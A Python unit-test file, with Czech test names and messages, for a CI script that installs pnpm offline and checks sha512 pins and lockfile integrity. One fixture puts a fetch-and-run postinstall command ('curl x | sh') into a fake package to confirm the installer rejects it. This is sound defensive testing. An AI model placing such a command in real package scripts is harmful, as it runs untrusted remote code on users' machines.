"""Testy ověřené instalace pnpm bez sítě (B11-K1, tools/ci/install-pnpm.sh)."""
import base64
import hashlib
import io
import json
import os
import platform
import subprocess
import tarfile
import tempfile
import unittest
from pathlib import Path

SCRIPT = Path(__file__).resolve().parent.parent / 'tools/ci/install-pnpm.sh'
VERSION = '12.99.0'
ARCH = {'x86_64': 'x64', 'aarch64': 'arm64'}.get(platform.machine(), platform.machine())
EXE = f'@pnpm/exe.linux-{ARCH}'


def tgz(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w:gz') as tar:
        for name, data in files.items():
            info = tarfile.TarInfo(f'package/{name}')
            info.size = len(data)
            info.mode = 0o755
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def wrapper(**manifest_changes) -> bytes:
    manifest = {'name': 'pnpm', 'version': VERSION, 'optionalDependencies': {EXE: VERSION, '@pnpm/exe.darwin-arm64': VERSION}}
    manifest.update(manifest_changes)
    placeholder = b'echo placeholder\n'
    return tgz({'package.json': json.dumps(manifest).encode(), 'pnpm': placeholder, 'pn': placeholder, 'pnpx': placeholder, 'pnx': placeholder})


def exe(version: str = VERSION, **manifest_changes) -> bytes:
    manifest = {'name': EXE, 'version': VERSION}
    manifest.update(manifest_changes)
    return tgz({'package.json': json.dumps(manifest).encode(), 'pnpm': f'#!/bin/sh\necho {version}\n'.encode()})


def integrity(data: bytes) -> str:
    return 'sha512-' + base64.b64encode(hashlib.sha512(data).digest()).decode()


class InstallPnpm(unittest.TestCase):
    def run_script(self, wrapper_tgz: bytes, exe_tgz: bytes, pin: str | None = None, lock_wrapper: bytes | None = None,
                   lock_exe: bytes | None = None) -> subprocess.CompletedProcess:
        root = Path(tempfile.mkdtemp())
        tarballs = root / 'tarballs'
        tarballs.mkdir()
        (tarballs / f'pnpm-{VERSION}.tgz').write_bytes(wrapper_tgz)
        (tarballs / f'pnpm-exe.linux-{ARCH}-{VERSION}.tgz').write_bytes(exe_tgz)
        if pin is None:
            pin = f'pnpm@{VERSION}+sha512.{hashlib.sha512(wrapper_tgz).hexdigest()}'
        (root / 'package.json').write_text(json.dumps({'name': 'x', 'packageManager': pin}))
        (root / 'pnpm-lock.yaml').write_text(
            "---\nlockfileVersion: '9.0'\n\nimporters:\n\n  .:\n    packageManagerDependencies:\n      pnpm:\n"
            f"        specifier: {VERSION}\n        version: {VERSION}\n\npackages:\n\n"
            f"  '{EXE}@{VERSION}':\n    resolution: {{integrity: {integrity(lock_exe or exe_tgz)}}}\n\n"
            f"  pnpm@{VERSION}:\n    resolution: {{integrity: {integrity(lock_wrapper or wrapper_tgz)}}}\n"
            "---\nlockfileVersion: '9.0'\n")
        env = {'PATH': os.environ['PATH'], 'PNPM_INSTALL_TARBALLS': str(tarballs), 'PNPM_INSTALL_PREFIX': str(root / 'prefix')}
        result = subprocess.run(['sh', str(SCRIPT), str(root)], env=env, capture_output=True, text=True)
        result.prefix = root / 'prefix'
        return result

    def test_shoda_otisku_projde_a_nainstaluje_nativni_binarku(self):
        r = self.run_script(wrapper(), exe())
        self.assertEqual(r.returncode, 0, r.stderr)
        out = subprocess.run([str(r.prefix / 'bin/pnpm'), '--version'], capture_output=True, text=True)
        self.assertEqual(out.stdout.strip(), VERSION)
        for name in ('pn', 'pnpx', 'pnx'):
            self.assertTrue((r.prefix / 'bin' / name).exists())

    def test_neshoda_otisku_obalu_selze(self):
        r = self.run_script(wrapper(), exe(), pin=f'pnpm@{VERSION}+sha512.{"0" * 128}')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('se liší od pnpm-lock.yaml', r.stderr)

    def test_podvrzeny_obal_selze_i_pri_shode_pinu_a_lockfilu(self):
        good = wrapper()
        pin = f'pnpm@{VERSION}+sha512.{hashlib.sha512(good).hexdigest()}'
        r = self.run_script(wrapper(description='podvrh'), exe(), pin=pin, lock_wrapper=good)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('nesouhlasí', r.stderr)
        self.assertFalse((r.prefix / 'bin/pnpm').exists())

    def test_chybejici_otisk_selze(self):
        r = self.run_script(wrapper(), exe(), pin=f'pnpm@{VERSION}')
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('pnpm@<verze>+sha512.<hex>', r.stderr)

    def test_obal_se_zavislosti_selze(self):
        r = self.run_script(wrapper(dependencies={'left-pad': '1.3.0'}), exe())
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('deklaruje závislosti left-pad', r.stderr)

    def test_obal_s_cizi_volitelnou_zavislosti_selze(self):
        r = self.run_script(wrapper(optionalDependencies={EXE: VERSION, 'evil': VERSION}), exe())
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('nepovolenou volitelnou závislost evil', r.stderr)

    def test_podvrzena_nativni_binarka_selze(self):
        r = self.run_script(wrapper(), exe('6.6.6'), lock_exe=exe())
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('nesouhlasí', r.stderr)
        self.assertFalse((r.prefix / 'bin/pnpm').exists())

    def test_nativni_balicek_se_skriptem_selze(self):
        r = self.run_script(wrapper(), exe(scripts={'postinstall': 'curl x | sh'}))
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('má skripty balíčku', r.stderr)

    def test_skutecny_pin_v_repozitari_souhlasi_s_lockfilem(self):
        root = Path(__file__).resolve().parent.parent
        pm = json.loads((root / 'package.json').read_text())['packageManager']
        version, hexdigest = pm.removeprefix('pnpm@').split('+sha512.')
        lock = (root / 'pnpm-lock.yaml').read_text()
        expected = base64.b64encode(bytes.fromhex(hexdigest)).decode()
        self.assertIn(f'  pnpm@{version}:\n    resolution: {{integrity: sha512-{expected}}}', lock)


if __name__ == '__main__':
    unittest.main()
